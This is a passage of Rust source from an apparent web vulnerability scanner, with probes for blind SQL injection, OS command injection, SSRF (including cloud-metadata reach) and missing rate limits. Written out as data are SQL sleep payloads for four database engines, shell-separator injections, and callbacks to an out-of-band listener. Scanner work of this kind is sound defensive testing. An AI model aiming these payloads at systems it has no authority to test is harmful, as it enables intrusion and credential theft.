        let value = |not: &str, clause: &str| json!(format!("{base}{joined}{not}{clause}{end}"));
        let asked = Conditions {
            plain: (value("", holds), value("", fails)),
            negated: (value(not, fails), value(not, holds)),
        };
        if let Some((t, f)) = splits(client, site, &mut normal, &asked).await {
            return Some(finding(
                "sqli",
                "SQL injection (boolean-based blind)",
                "high",
                site,
                format!(
                    "A tautology and a contradiction injected into the {} produced consistently different result sets (true={} bytes, false={} bytes), and with a NOT in front of both conditions the two answers changed places, indicating the value is evaluated inside a SQL query.",
                    site.where_label(),
                    t.body.len(),
                    f.body.len()
                ),
            ));
        }
    }
    // 3) time-based blind. Cover the four major engines' delay primitives, not just MySQL/Postgres:
    // an ASP.NET / .aspx back-end is almost always MSSQL, which has neither SLEEP() nor pg_sleep() -
    // it needs `WAITFOR DELAY` (as a stacked statement), and Oracle needs DBMS_LOCK.SLEEP. Without
    // these, a blind SQLi on a SQL Server target is completely invisible to timing.
    let mut payloads = vec![
        // MySQL / MariaDB
        format!("' AND SLEEP({SLEEP_SECS})-- -"),
        format!("\" AND SLEEP({SLEEP_SECS})-- -"),
        format!("' AND SLEEP({SLEEP_SECS})#"),
        format!(" AND SLEEP({SLEEP_SECS})"),
        // PostgreSQL
        format!("');SELECT pg_sleep({SLEEP_SECS})-- -"),
        format!(" AND {SLEEP_SECS}=(SELECT {SLEEP_SECS} FROM PG_SLEEP({SLEEP_SECS}))"),
        // MSSQL (SQL Server) - stacked WAITFOR DELAY, numeric and both quote contexts
        format!(";WAITFOR DELAY '0:0:{SLEEP_SECS}'-- -"),
        format!("';WAITFOR DELAY '0:0:{SLEEP_SECS}'-- -"),
        format!("\";WAITFOR DELAY '0:0:{SLEEP_SECS}'-- -"),
        // Oracle
        format!("' AND DBMS_LOCK.SLEEP({SLEEP_SECS})-- -"),
    ];
    if !more_rows {
        // The quoted forms again, closing the literal instead of commenting out what
        // follows it. WAITFOR has none: it is a statement of its own.
        payloads.extend([
            format!("' AND SLEEP({SLEEP_SECS}) AND '1'='1"),
            format!("\" AND SLEEP({SLEEP_SECS}) AND \"1\"=\"1"),
            format!(
                "' AND {SLEEP_SECS}=(SELECT {SLEEP_SECS} FROM PG_SLEEP({SLEEP_SECS})) AND '1'='1"
            ),
        ]);
    }
    payloads.retain(|p| !held_back(p));
    // As in `probe_cmdi`: the bar comes from this host's own responses.
    let bar = match crate::probe::timing(&site.url, SLEEP_SECS, SLEEP_THRESHOLD_MS) {
        crate::probe::Timing::Above(ms) => ms,
        crate::probe::Timing::Hopeless { .. } => return unhandled,
    };
    for p in payloads {
        let r = send_site(client, site, &format!("{base}{p}")).await;
        if r.as_ref().map(|x| x.elapsed_ms >= bar).unwrap_or(false) {
            // Neutralise the delay for the control run: SLEEP(5)->SLEEP(0) (also covers
            // DBMS_LOCK.SLEEP), pg_sleep, PG_SLEEP, and WAITFOR's '0:0:5'->'0:0:0'.
            let zero = p
                .replace(&format!("SLEEP({SLEEP_SECS})"), "SLEEP(0)")
                .replace(&format!("pg_sleep({SLEEP_SECS})"), "pg_sleep(0)")
                .replace(&format!("PG_SLEEP({SLEEP_SECS})"), "PG_SLEEP(0)")
                .replace(&format!("0:0:{SLEEP_SECS}"), "0:0:0");
            let rc = send_site(client, site, &format!("{base}{zero}")).await;
            let again = send_site(client, site, &format!("{base}{p}")).await;
            let ctrl_fast = rc.map(|x| x.elapsed_ms < bar).unwrap_or(false);
            let repro = again.map(|x| x.elapsed_ms >= bar).unwrap_or(false);
            if ctrl_fast && repro {
                return Some(finding(
                    "sqli",
                    "SQL injection (time-based blind)",
                    "high",
                    site,
                    format!(
                        "A `SLEEP({SLEEP_SECS})` injected into the {} delayed the response past {}ms - a bar set from this host's own slow-normal response time, not a constant - while a `SLEEP(0)` control returned promptly and the delay reproduced.",
                        site.where_label(),
                        bar
                    ),
                ));
            }
        }
    }
    unhandled
}

// ---------------------------------------------------------------- OS command injection
async fn probe_cmdi(
    client: &Client,
    site: &Site,
    more_rows: bool,
    oast: Option<&crate::oast::OastClient>,
    oob_reg: Option<&crate::oast::OastReg>,
    oob_queue: Option<&OobQueue>,
) -> Option<Value> {
    let base = &site.base_value;
    // A `;` ends a SQL statement as well as a shell command, and a driver that runs
    // several statements in one call runs the first one as cut. `|` starts a command
    // in the same places.
    let mut separators = vec![";", "|", "&&", "$(", "`"];
    if !more_rows {
        separators.retain(|sep| !reaches_more_rows(sep));
    }

    // Fast, zero-FP oracle for the common reflected case: when the target echoes command output,
    // a shell-EVALUATED arithmetic marker shows up computed in the response, while the literal
    // payload (which carries the un-evaluated `$((a*b))`) never contains the product. So a match is
    // proof a shell ran the command - one request per separator, no sleeps, no OAST budget spent.
    // Tried first because it is both the cheapest and the most reliable signal when output reflects.
    {
        let prod = CMDI_ECHO_A * CMDI_ECHO_B; // computed here; the target's shell must reproduce it
        let marker = format!("zZcx{prod}xcZz");
        for &sep in &separators {
            let close = match sep {
                "$(" => ")",
                "`" => "`",
                _ => "",
            };
            let pl = format!("{base}{sep}echo zZcx$(({CMDI_ECHO_A}*{CMDI_ECHO_B}))xcZz{close}");
            if let Some(r) = send_site(client, site, &pl).await {
                if r.body.contains(&marker) {
                    return Some(finding(
                        "cmdi",
                        "OS command injection (output reflected)",
                        "critical",
                        site,
                        format!(
                            "A shell-evaluated arithmetic marker injected into the {} (separator `{sep}`) came back computed in the response, while the literal payload only ever carries the un-evaluated expression -- the value is executed by a shell.",
                            site.where_label()
                        ),
                    ));
                }
            }
        }
    }

    // Blind, out-of-band. Fire and park: the callback is checked once at the end
    // of the pass rather than waited on here. See `PendingOob`.
    if let (Some(oc), Some(reg), Some(q)) = (oast, oob_reg, oob_queue) {
        let (host, marker) = oc.host_marked(reg);
        for &sep in &separators {
            for command in call_home(sep, &host) {
                let _ = send_site(client, site, &format!("{base}{command}")).await;
            }
        }
        if let Ok(mut v) = q.lock() {
            v.push(PendingOob {
                marker,
                finding: finding(
                    "cmdi",
                    "OS command injection (blind, OAST-confirmed)",
                    "critical",
                    site,
                    format!(
                        "A shell metacharacter + `curl`/`nslookup` injected into the {} produced an out-of-band callback to a host name that only a shell could complete: the payload names it with an expression (`$((a*b))`, or `%OS%` on Windows) and the callback came with its value -- the value is executed by a shell.",
                        site.where_label()
                    ),
                ),
                needs: Needs::Shell,
            });
        }
    }
    // What counts as a delay HERE, decided from what this host is doing now
    // rather than from a constant. See `probe::timing`.
    let bar = match crate::probe::timing(&site.url, SLEEP_SECS, SLEEP_THRESHOLD_MS) {
        crate::probe::Timing::Above(ms) => ms,
        crate::probe::Timing::Hopeless { .. } => return None,
    };
    for sep in separators {
        let close = if sep == "$(" {
            ")"
        } else if sep == "`" {
            "`"
        } else {
            ""
        };
        let pl = format!("{base}{sep}sleep {SLEEP_SECS}{close}");
        let r = send_site(client, site, &pl).await;
        if r.as_ref().map(|x| x.elapsed_ms >= bar).unwrap_or(false) {
            let ctrl = send_site(client, site, &format!("{base}{sep}sleep 0{close}")).await;
            let again = send_site(client, site, &pl).await;
            let ctrl_fast = ctrl.as_ref().map(|x| x.elapsed_ms < bar).unwrap_or(false);
            let repro = again.as_ref().map(|x| x.elapsed_ms >= bar).unwrap_or(false);

            // The delay has to TRACK the number we asked for, not merely exist.
            //
            // A threshold plus a control is not enough on a target that is
            // already slow: the payload request, the control and the retry are
            // three different moments, and a target under load answers some
            // quickly and some slowly whatever we send. Measured against
            // Mutillidae during a concurrent pass, that produced eight
            // command-injection findings on parameters with no shell behind
            // them at all - `do=logout` among them, which answers in 8ms when
            // asked on its own.
            //
            // Doubling the sleep is the discriminator. A real shell takes
            // roughly twice as long; a slow application has no reason to.
            let scales = if repro {
                let long = format!("{base}{sep}sleep {}{close}", SLEEP_SECS * 2);
                let base_ms = again.as_ref().map(|x| x.elapsed_ms).unwrap_or(0);
                match send_site(client, site, &long).await {
                    // Allow for jitter and for the app's own cost, which is
                    // present in both measurements: require most of the extra
                    // sleep to show up.
                    Some(x) => x.elapsed_ms >= base_ms + (SLEEP_SECS as u128 * 1000 * 6 / 10),
                    None => false,
                }
            } else {
                false
            };
            if ctrl_fast && repro && scales {
                return Some(finding(
                    "cmdi",
                    "OS command injection (time-based blind)",
                    "critical",
                    site,
                    format!(
                        "A shell `sleep {SLEEP_SECS}` injected into the {} (separator `{sep}`) delayed the response past {}ms - a bar set from this host's own slow-normal response time, not a constant - while `sleep 0` returned promptly, the delay reproduced, and doubling the sleep to {}s roughly doubled the delay. The response time tracks the number we asked for, which a merely slow application does not do.",
                        site.where_label(),
                        bar,
                        SLEEP_SECS * 2
                    ),
                ));
            }
        }
    }
    None
}

// ---------------------------------------------------------------- SSRF (API7, OAST-confirmed)
/// Param names that commonly carry a URL/host the server then fetches. SSRF is only meaningful on
/// these (or on a value that already looks like a URL); firing on every string param would burn OAST
/// registrations and add noise for no signal.
/// Does this parameter name match one of a class's hint words?
///
/// Substring for a real word, exact for a short one. `REDIRECT_HINT` carries
/// "u", "r" and "to", and matched by substring those make `username`,
/// `password` and `author` redirect parameters - which is to say the gate was
/// letting nearly every parameter on every target through, and the class was
/// paying four requests a site for it. A one- or two-letter parameter really is
/// sometimes a redirect target, so the words stay; only the matching narrows.
fn hint_matches(name: &str, hints: &[&str]) -> bool {
    hints.iter().any(|h| {
        if h.len() <= 2 {
            name == *h
        } else {
            name.contains(h)
        }
    })
}

static SSRF_HINT: &[&str] = &[
    "url",
    "uri",
    "link",
    "src",
    "source",
    "dest",
    "destination",
    "target",
    "callback",
    "webhook",
    "hook",
    "feed",
    "rss",
    "image",
    "img",
    "avatar",
    "photo",
    "proxy",
    "fetch",
    "load",
    "domain",
    "host",
    "site",
    "page",
    "redirect",
    "next",
    "returnurl",
    "continue",
    "reference",
    "endpoint",
    "upstream",
    "remote",
    "download",
];

fn looks_like_url(v: &str) -> bool {
    v.starts_with("http://")
        || v.starts_with("https://")
        || v.starts_with("//")
        || v.contains("://")
}

/// Blind SSRF: supply a URL pointing at our OAST listener in a URL-bearing param; if the server
/// fetches it we get an out-of-band callback. OAST-confirmed = no false positives. Reuses the same
/// managed/BYO OAST client the cmdi probe uses.
#[allow(clippy::too_many_arguments)]
async fn probe_ssrf(
    client: &Client,
    client_nr: Option<&Client>,
    site: &Site,
    oast: Option<&crate::oast::OastClient>,
    oob_reg: Option<&crate::oast::OastReg>,
    oob_queue: Option<&OobQueue>,
    // Already filtered to what the operator authorised; see the driver.
    chain_targets: &[crate::chain::InternalTarget],
    ssrf_sites: &std::sync::Mutex<Vec<Site>>,
) -> Option<Value> {
    let name = site.param.to_lowercase();
    let hinted = hint_matches(&name, SSRF_HINT);
    if !hinted && !looks_like_url(&site.base_value) {
        return None;
    }
    // The version that reads back comes FIRST, and needs no listener.
    //
    // It used to sit after the OAST gate, which made it unreachable in exactly
    // the deployments it exists for: an engine with no out-of-band endpoint, or
    // a target with no route to the internet. An SSRF confined to internal
    // addresses produces no callback by definition, so gating the internal
    // check on the external one meant the dangerous case could only be found
    // when the harmless one already had been.
    if let Some(f) = probe_ssrf_reflected(client_nr.unwrap_or(client), site, chain_targets).await {
        // Remember where the fetch works. Addresses learned later in the pass
        // need somewhere to be aimed, and this is it.
        if let Ok(mut v) = ssrf_sites.lock()
            && !v.iter().any(|x| x.url == site.url && x.param == site.param)
        {
            v.push(site.clone());
        }
        return Some(f);
    }
    let oc = oast?;
    let reg = oob_reg?;
    let q = oob_queue?;
    let (host, marker) = oc.host_marked(reg);
    // Send the payloads with a client that does NOT follow redirects.
    //
    // An open redirect answers 302 to wherever you point it, and a
    // redirect-following client then fetches our own listener - so the callback
    // arrives, and "the server fetched it" is false: WE fetched it. That is not
    // hypothetical; it reported SSRF on Crawlground's `/api/redirect`, which
    // only ever sets a Location header. Refusing to follow makes the callback
    // mean what the finding says it means.
    let sender = client_nr.unwrap_or(client);
    let mut redirected_to_listener = false;
    for payload in [
        format!("http://{host}/"),
        format!("https://{host}/"),
        format!("http://{host}/{}", site.param),
    ] {
        if let Some(r) = send_site(sender, site, &payload).await {
            if (300..400).contains(&r.status)
                && r.location
                    .as_deref()
                    .map(|l| l.contains(&host))
                    .unwrap_or(false)
            {
                redirected_to_listener = true;
            }
        }
    }
    if redirected_to_listener {
        // The endpoint pointed a browser at our listener rather than fetching
        // it. That is an open redirect, which probe_open_redirect reports, and
        // it is not SSRF. Nothing is parked, so a callback arriving from a
        // browser following that redirect cannot be read as a fetch.
        return None;
    }
    // Park it. The callbacks read while the pass runs say at its end whether the
    // server actually fetched our listener.
    if let Ok(mut v) = q.lock() {
        let mut looked_up = finding(
            "ssrf",
            "Host name in a supplied URL looked up (out-of-band)",
            "low",
            site,
            format!(
                "The host name of a URL pointing at our out-of-band listener, supplied in the {}, was looked up, and no request followed. The server may be checking the address before it refuses it, or its outbound requests may be blocked. A fetch was not seen, so this is not a confirmed request forgery: see what the parameter does with an address the server can reach.",
                site.where_label()
            ),
        );
        looked_up["confidence"] = json!("tentative");
        v.push(PendingOob {
            marker,
            needs: Needs::Request { looked_up },
            finding: finding(
                "ssrf",
                "Server-side request forgery (blind, OAST-confirmed)",
                "high",
                site,
                format!(
                    "A URL pointing at our out-of-band listener, supplied in the {}, was fetched by the server: it makes outbound requests to attacker-controlled destinations (SSRF), which can reach internal-only services and cloud metadata endpoints.",
                    site.where_label()
                ),
            ),
        });
    }
    None
}

/// SSRF confirmed by reading the fetch back, then followed where it leads.
///
/// Costs nothing on a parameter that is not an SSRF: the canary fetch and one
/// payload, and it stops there unless the target's own page comes back through
/// the parameter.
async fn probe_ssrf_reflected(
    client: &Client,
    site: &Site,
    chain_targets: &[crate::chain::InternalTarget],
) -> Option<Value> {
    // A page of the target, fetched by us, so we know what it says before we
    // ask the server to say it.
    let root = origin_of(&site.url)?;
    // One fetch of the canary page per host, not one per candidate parameter.
    let candidates = match crate::ssrf::cached_canary(&root) {
        Some(c) => c,
        None => {
            let canary = probe::send(client, "GET", &root, None).await?;
            crate::ssrf::canary_tokens_for(&root, &canary.body)
        }
    };
    if candidates.is_empty() {
        trace_ssrf(site, "no distinctive text on the site root to look for");
        return None;
    }

    // A candidate that already appears in the endpoint's ordinary answer proves
    // nothing: site-wide chrome is on both pages whether or not anything was
    // fetched. Take the first candidate that is not.
    let base = send_site(client, site, &site.base_value).await?;
    let Some(token) = candidates.iter().find(|t| !base.body.contains(*t)).cloned() else {
        trace_ssrf(
            site,
            "every candidate token already appears in the ordinary answer",
        );
        return None;
    };

    let hit = send_site(client, site, &root).await?;
    if !hit.body.contains(&token) {
        trace_ssrf(
            site,
            &format!(
                "asked it to fetch {root} and the answer did not carry `{token}` (got {} bytes)",
                hit.body.len()
            ),
        );
        return None;
    }

    // Control: the same parameter pointed somewhere nothing can answer. An
    // endpoint that echoes a whole response body whatever you give it would
    // otherwise read as SSRF.
    let ctrl = send_site(client, site, crate::ssrf::CLOSED_INTERNAL).await?;
    if ctrl.body.contains(&token) {
        trace_ssrf(
            site,
            "a closed port produced the token too, so it echoes rather than fetches",
        );
        return None;
    }

    // Confirmed. Now one request per internal address, once per host, with a
    // short deadline - see `ssrf::INTERNAL_TIMEOUT`.
    let host = host_of(&site.url);
    let mut reached = crate::ssrf::cached_internal(&host).unwrap_or_default();
    let mut worst = if reached.is_empty() {
        "high"
    } else {
        "critical"
    };
    if crate::ssrf::cached_internal(&host).is_none() {
        for svc in crate::ssrf::INTERNAL {
            let headers: Vec<(String, String)> = svc
                .headers
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect();
            let (url, body) = site.render(svc.url);
            let sent = tokio::time::timeout(
                crate::ssrf::INTERNAL_TIMEOUT,
                probe::send_with(
                    client,
                    &site.method,
                    &url,
                    body.as_ref().map(|(b, c)| (b.as_str(), *c)),
                    &headers,
                ),
            )
            .await;
            let Ok(Some(r)) = sent else {
                continue;
            };
            if crate::ssrf::identify(&r.body).is_some() {
                reached.push(crate::ssrf::reach_note(svc));
                worst = "critical";
            }
        }
        crate::ssrf::remember_internal(&host, &reached);
    }

    // The chain. Addresses another engine observed on this estate, each one
    // re-tested through the SSRF just confirmed above. `ctrl` is control A: what
    // this application says when a fetch cannot connect.
    let mut chained: Vec<Value> = Vec::new();
    // Control B is a property of the HOST, not of the port we were told about,
    // so it is taken once per host however many addresses on it were observed.
    let mut control_b: std::collections::HashMap<String, String> = std::collections::HashMap::new();
    for t in chain_targets.iter().take(crate::chain::MAX_TARGETS) {
        let cb = match control_b.get(&t.host) {
            Some(b) => b.clone(),
            None => {
                let Some(r) = fetch_through(client, site, &t.control_url()).await else {
                    continue;
                };
                control_b.insert(t.host.clone(), r.body.clone());
                r.body
            }
        };
        let Some(hit) = fetch_through(client, site, &t.url()).await else {
            continue;
        };
        if !crate::chain::answered(&hit.body, &ctrl.body, &cb) {
            continue;
        }
        chained.push(crate::chain::reached_note(
            t,
            crate::chain::banner_echo(&t.banner, &hit.body),
        ));
    }
    if !chained.is_empty() {
        worst = "critical";
    }

    let where_to = if reached.is_empty() {
        "No cloud metadata service answered, so this instance is either not in one or is running \
         IMDSv2, which requires a token this probe deliberately does not try to obtain. The bug is \
         the same; only the shortest path off it is missing."
            .to_string()
    } else {
        format!(
            "It reaches {}, which is the escalation: those services answer any request from inside \
             the instance and hand out the role credentials the instance runs as. This probe asked \
             each one for its INDEX and stopped there - it did not fetch a credential, and a \
             scanner holding somebody's live cloud session keys would be a worse problem than the \
             one it found.",
            reached
                .iter()
                .filter_map(|v| v.get("service").and_then(|s| s.as_str()))
                .collect::<Vec<_>>()
                .join(", ")
        )
    };
    // The chain, stated as what was demonstrated rather than what it implies.
    let chain_line = if chained.is_empty() {
        String::new()
    } else {
        format!(
            " Through this same parameter it also reached {}, each confirmed by asking for it and \
             then asking for a closed port on the SAME host: the service answered and the closed \
             port produced this application's ordinary fetch failure, so the difference is the \
             service and not the network. These addresses were not guessed from the finding list - \
             another engine observed them on this estate, they are inside the scope you authorised, \
             and each one was re-tested through this bug before it was named.",
            chained
                .iter()
                .map(|v| {
                    let h = v.get("host").and_then(|x| x.as_str()).unwrap_or("?");
                    let p = v.get("port").and_then(|x| x.as_u64()).unwrap_or(0);
                    match v.get("service").and_then(|x| x.as_str()) {
                        Some(svc) => format!("{h}:{p} ({svc})"),
                        None => format!("{h}:{p}"),
                    }
                })
                .collect::<Vec<_>>()
                .join(", ")
        )
    };

    let mut f = Finding::new(
        "plessor-ssrf",
        "ssrf",
        "Server-side request forgery (response returned to the caller)",
        worst,
        &site.url,
    )
    .method(&site.method)
    .param(&site.param)
    .location(site.where_token())
    .describe(format!(
        "A URL supplied in the {} was fetched by the server and its body returned in the \
         response: text from a different page of this application came back through `{}`, while \
         the same parameter pointed at a closed port did not. The server makes requests on demand \
         and shows the answers, so every address reachable from it is reachable from outside - \
         loopback services with no authentication because \"only the app can reach them\", \
         internal admin panels, and the private ranges. Unlike the out-of-band case, this one \
         needs no route to the internet, so a firewalled deployment does not mitigate it. {}{}",
        site.where_label(),
        site.param,
        where_to,
        chain_line
    ))
    .with("internal_reach", json!(reached));
    if !chained.is_empty() {
        f = f.with("reached_internal_services", json!(chained));
    }
    if !reached.is_empty() || !chained.is_empty() {
        f = f.with("chained", json!(true));
    }
    Some(f.build())
}

/// `http://host:port/` for a URL, which is the page the canary comes from.
fn origin_of(url: &str) -> Option<String> {
    let (scheme, rest) = url.split_once("://")?;
    let host = rest.split('/').next()?;
    (!host.is_empty()).then(|| format!("{scheme}://{host}/"))
}

// ---------------------------------------------------------------- resource consumption (API4)
/// Sensitive endpoints where a missing rate limit is directly exploitable (credential stuffing,
/// OTP/2FA brute-force, password-reset abuse, signup flooding). Scoped to these to stay high-signal
/// rather than flagging every read endpoint that happens not to throttle.
///
/// These name such a flow wherever they stand in a word of the path, as in `/dologin`.
static SENSITIVE_PART: &[&str] = &[
    "login",
    "password",
    "passwd",
    "forgot",
    "signup",
    "verify",
    "recover",
    "oauth",
    "authentic",
];
/// These are also part of ordinary words (authors, presets, footprint, designing), so they name
/// one only as a whole word or at the end of one, as in `/sendotp`.
static SENSITIVE_WORD: &[&str] = &[
    "auth",
    "authorize",
    "token",
    "tokens",
    "otp",
    "totp",
    "mfa",
    "2fa",
    "twofa",
    "verification",
    "reset",
    "register",
    "registration",
    "signin",
];

/// Does the path of `url` name one of those flows? The path alone: a host called
/// `auth.example.com` or a query that carries a `csrf_token` says nothing about the endpoint.
fn names_a_sensitive_flow(url: &str) -> bool {
    path_only(url).split('/').any(|segment| {
        let words = path_words(segment);
        words.iter().any(|w| {
            let named = |p: &&str| match *p {
                "login" => names_a_login(w),
                p => w.contains(p),
            };
            SENSITIVE_PART.iter().any(named)
                || (!w.ends_with("preset") && SENSITIVE_WORD.iter().any(|s| w.ends_with(s)))
        }) || words
            .windows(2)
            .any(|w| matches!(w.concat().as_str(), "signin" | "signup" | "login"))
    })
}

/// Does `word` hold "login" as a word? `bloginfo`, `cataloginventory` and `dialoginput` hold
/// it across the end of one word and the start of another.
fn names_a_login(word: &str) -> bool {
    // What follows the `in` of info, index, inventory, input, init, insert, install, internal
    // and interface.
    const ACROSS: &[&str] = &[
        "dex", "ventory", "put", "it", "sert", "stall", "ternal", "terface",
    ];
    word.match_indices("login").any(|(at, login)| {
        let after = &word[at + login.len()..];
        let across =
            matches!(after, "g" | "fo" | "fos") || ACROSS.iter().any(|end| after.starts_with(end));
        !across
    })
}

/// The words of a path segment or another name, lowercased: `resetPassword`, `reset-password` and
/// `reset_password.php` all begin with `reset` and `password`. A number at the end of a word
/// is not part of it: `signin2` is `signin`.
pub(crate) fn path_words(segment: &str) -> Vec<String> {
    let mut words = vec![String::new()];
    let chars: Vec<char> = segment.chars().collect();
    for (i, c) in chars.iter().enumerate() {
        // A capital opens a word after a small letter, and before one: `verifyOTP`, `OTPVerify`.
        // After a digit it takes two of them: `s3Delete`, and not `2FA` or `2Fa`.
        let small = |at: usize| chars.get(at).is_some_and(char::is_ascii_lowercase);
        let opens = c.is_ascii_uppercase()
            && i > 0
            && match chars[i - 1] {
                before if before.is_ascii_lowercase() => true,
                before if before.is_ascii_uppercase() => small(i + 1),
                before => before.is_ascii_digit() && small(i + 1) && small(i + 2),
            };
        if opens || !c.is_ascii_alphanumeric() {
            words.push(String::new());
        }
        if c.is_ascii_alphanumeric() {
            words.last_mut().unwrap().push(c.to_ascii_lowercase());
        }
    }
    for w in &mut words {
        w.truncate(w.trim_end_matches(|c: char| c.is_ascii_digit()).len());
    }
    words.retain(|w| !w.is_empty());
    words
}

/// An identity that cannot exist, for bursts that might trip a lockout.
///
/// `.invalid` is reserved by RFC 2606 precisely so it can never resolve to
/// anyone, and the prefix says who sent it if it turns up in a log.
fn probe_identity() -> String {
    // Unique per process so two concurrent scans of one target do not share a
    // phantom account, and stable within a burst so the twenty attempts look
    // like twenty attempts by one caller rather than twenty callers.
    use std::sync::atomic::{AtomicU64, Ordering};
    use std::time::{SystemTime, UNIX_EPOCH};
    static SEQ: AtomicU64 = AtomicU64::new(0);
    static RUN: LazyLock<u64> = LazyLock::new(|| {
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0)
    });
    let n = SEQ.fetch_add(1, Ordering::Relaxed);
    format!("cfx-ratelimit-probe-{}-{n}@example.invalid", *RUN)
}

/// Is this field the thing an account lockout counts against?
///
/// The value matters as well as the name. DVWA's login form carries
/// `Login=Login`, a submit control whose name happens to be one of these words;
/// rewriting it would stop the form submitting at all and the burst would
/// measure nothing. A control that repeats its own name is a button.
fn is_identity_field(name: &str, value: &str) -> bool {
    let n = name.to_ascii_lowercase().replace('-', "_");
    if n.eq_ignore_ascii_case(value.trim()) {
        return false;
    }
    matches!(
        n.as_str(),
        "username"
            | "user_name"
            | "email"
            | "e_mail"
            | "login"
            | "login_name"
            | "account"
            | "userid"
            | "user_id"
            | "user"
    )
}

/// What a `code` or a `token` that is meant for one person is called after.
static CODE_FOR: &[&str] = &[
    "otp",
    "totp",
    "mfa",
    "2fa",
    "sms",
    "email",
    "auth",
    "login",
    "security",
    "verify",
    "verification",
    "confirm",
    "confirmation",
    "activation",
    "reset",
    "recovery",
    "backup",
];

/// Is this the token by which an application knows its own form? It says nothing about who
/// sends the form, and nobody guesses it.
pub(crate) fn is_anti_forgery(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    [
        "csrf",
        "xsrf",
        "authenticity",
        "antiforgery",
        "requestverificationtoken",
    ]
    .iter()
    .any(|w| n.contains(w))
        // Laravel's, and Symfony's `form[_token]`.
        || n == "_token"
        || n.ends_with("[_token]")
}

/// Is `name`, a field of a form that asks for a password, the form's own token under a name that
/// [`is_anti_forgery`] cannot tell from another token's: `logintoken`, `user_token`, `form_key`?
/// A bare `token` is one there, and an `otp_token` is a code.
fn is_token_beside_a_password(name: &str) -> bool {
    let words = path_words(name);
    let ends_so = |w: &String| w.ends_with("token") || w.ends_with("nonce");
    (words.last().is_some_and(ends_so) || words == ["form", "key"])
        && (words.len() == 1 || !is_code_field(name))
        && !is_credential_field(name)
}

/// Is this field a code someone was sent, as `otp`, `pin2` and `reset_token` are? A bare
/// `code` or `token` counts, and not one of another kind: a `csrf_token`, a `country_code`.
fn is_code_field(name: &str) -> bool {
    let words = path_words(name);
    match words.last().map(String::as_str) {
        Some("pin" | "passcode" | "mfa" | "2fa") => true,
        Some("code" | "token") => {
            words.len() == 1 || CODE_FOR.contains(&words[words.len() - 2].as_str())
        }
        last => last.is_some_and(|w| w.ends_with("otp")),
    }
}

/// Does a request to `url` with the fields `body` try something a sign-in flow would count: a
/// password or a code that is filled in, or, where the request `acts` and asks for neither, an
/// account to act on? Loading the page of a form tries nothing, and neither does sending the
/// form in empty, with no more than its own token or with the name of a provider to sign in at.
fn tries_something(url: &str, body: &[BodyField], acts: bool) -> bool {
    let fields = fields_asked(url, body);
    let filled = |(_, value): &&(String, String)| !value.is_empty();
    if fields.iter().any(|(n, _)| is_credential_field(n)) {
        return fields
            .iter()
            .filter(filled)
            .any(|(n, _)| is_credential_field(n));
    }
    // All of them, since a `token` beside a code is most often the form's own.
    if fields.iter().any(|(n, _)| is_code_field(n)) {
        return fields
            .iter()
            .filter(|(n, _)| is_code_field(n))
            .all(|f| filled(&f));
    }
    let on_an_account = fields
        .iter()
        .filter(filled)
        .any(|(n, value)| is_identity_field(n, value));
    let to_a_phone = || {
        body.iter().any(|f| {
            path_words(&f.name)
                .iter()
                .any(|w| PHONE.contains(&w.as_str()))
        })
    };
    // `/resend-otp` takes the account from the session, so an empty request to it sends one.
    let sends = || {
        path_only(url)
            .split('/')
            .any(|s| path_words(s).iter().any(|w| w.contains("send")))
    };
    acts && (on_an_account || (all_filled("", body).unwrap_or(true) && (to_a_phone() || sends())))
}

/// The words of a field's name that say it holds the number of a phone.
const PHONE: &[&str] = &["phone", "mobile", "msisdn", "tel", "telephone", "cell"];

/// The fields a request to `url` with the fields `body` has, by name and value, besides the
/// form's own token.
fn fields_asked(url: &str, body: &[BodyField]) -> Vec<(String, String)> {
    let mut fields = every_field(url, body);
    fields.retain(|(n, _)| !is_anti_forgery(n));
    fields
}

fn every_field(url: &str, body: &[BodyField]) -> Vec<(String, String)> {
    let query = query_param_names(url).into_iter().map(|n| {
        let value = current_value(url, &n).unwrap_or_default();
        (n, value)
    });
    query
        .chain(body.iter().map(|f| (f.name.clone(), f.value.clone())))
        .collect()
}

/// Whether every field of a request to `url` with the fields `body` is filled in, the form's
/// own token included, or `None` where it has no other.
fn all_filled(url: &str, body: &[BodyField]) -> Option<bool> {
    let filled = || every_field(url, body).iter().all(|(_, v)| !v.is_empty());
    (!fields_asked(url, body).is_empty()).then(filled)
}

/// Replace identity fields in a query string with one that belongs to nobody.
fn anonymise_query(url: &str) -> String {
    let Some((head, query)) = url.split_once('?') else {
        return url.to_string();
    };
    let ident = probe_identity();
    let rebuilt: Vec<String> = query
        .split('&')
        .map(|pair| match pair.split_once('=') {
            Some((k, v)) if is_identity_field(k, v) => format!("{k}={ident}"),
            _ => pair.to_string(),
        })
        .collect();
    format!("{head}?{}", rebuilt.join("&"))
}

/// Missing rate limiting on a sensitive flow (OWASP API4). Send the baseline request twenty times
/// in a row; when every answer is the first one again, nothing counted the attempts. A limiter does
/// not have to say 429: it can lock the caller out with a 403, a 423 or a page of its own, and each
/// of those is a change of answer partway through. Deduped per (method, path) so a burst runs once,
/// not per param.
async fn probe_ratelimit(
    client: &Client,
    ep: &InjEndpoint,
    seen: &SeenSet,
    tx: &mpsc::UnboundedSender<Value>,
) -> Option<Value> {
    if !names_a_sensitive_flow(&ep.url) {
        return None;
    }
    let host = host_of(&ep.url);
    // Under a rate cap the requests go out as far apart as the cap says, so the target's own
    // limit is never reached and its absence cannot be told from its presence.
    if transport::limit::capped_url(&ep.url) {
        if seen_once(seen, format!("capped {host}")) {
            let _ = tx.send(json!({"type":"log","message": format!(
                "rate limit check on {host}: not run, because the scan's rate cap would send its \
                 requests too far apart to reach a limit"
            )}));
        }
        return None;
    }
    let method = ep.method_with_body();
    // Twenty rapid attempts against a login form is what this measures, and it is
    // also how an account gets locked. The endpoints that reach here are exactly
    // the ones that count failures: login, OTP, password reset. So the burst goes
    // out under an identity that cannot exist, and any lockout lands on nobody.
    // Rate limiting is nearly always per-IP or per-endpoint, which is what the
    // finding claims, so the measurement is unchanged.
    let burst_url = anonymise_query(&ep.url);
    let acts = matches!(method.as_str(), "POST" | "PUT" | "PATCH");
    let mut asked = ep.clone();
    let ident = probe_identity();
    let mut names_nobody = false;
    for f in &mut asked.body {
        if is_identity_field(&f.name, &f.value) {
            f.value = ident.clone();
            // `login` is the name of a form's button as often as of its account, and a crawl
            // lists both alike.
            names_nobody |= !f.name.eq_ignore_ascii_case("login");
        }
    }
    if !acts {
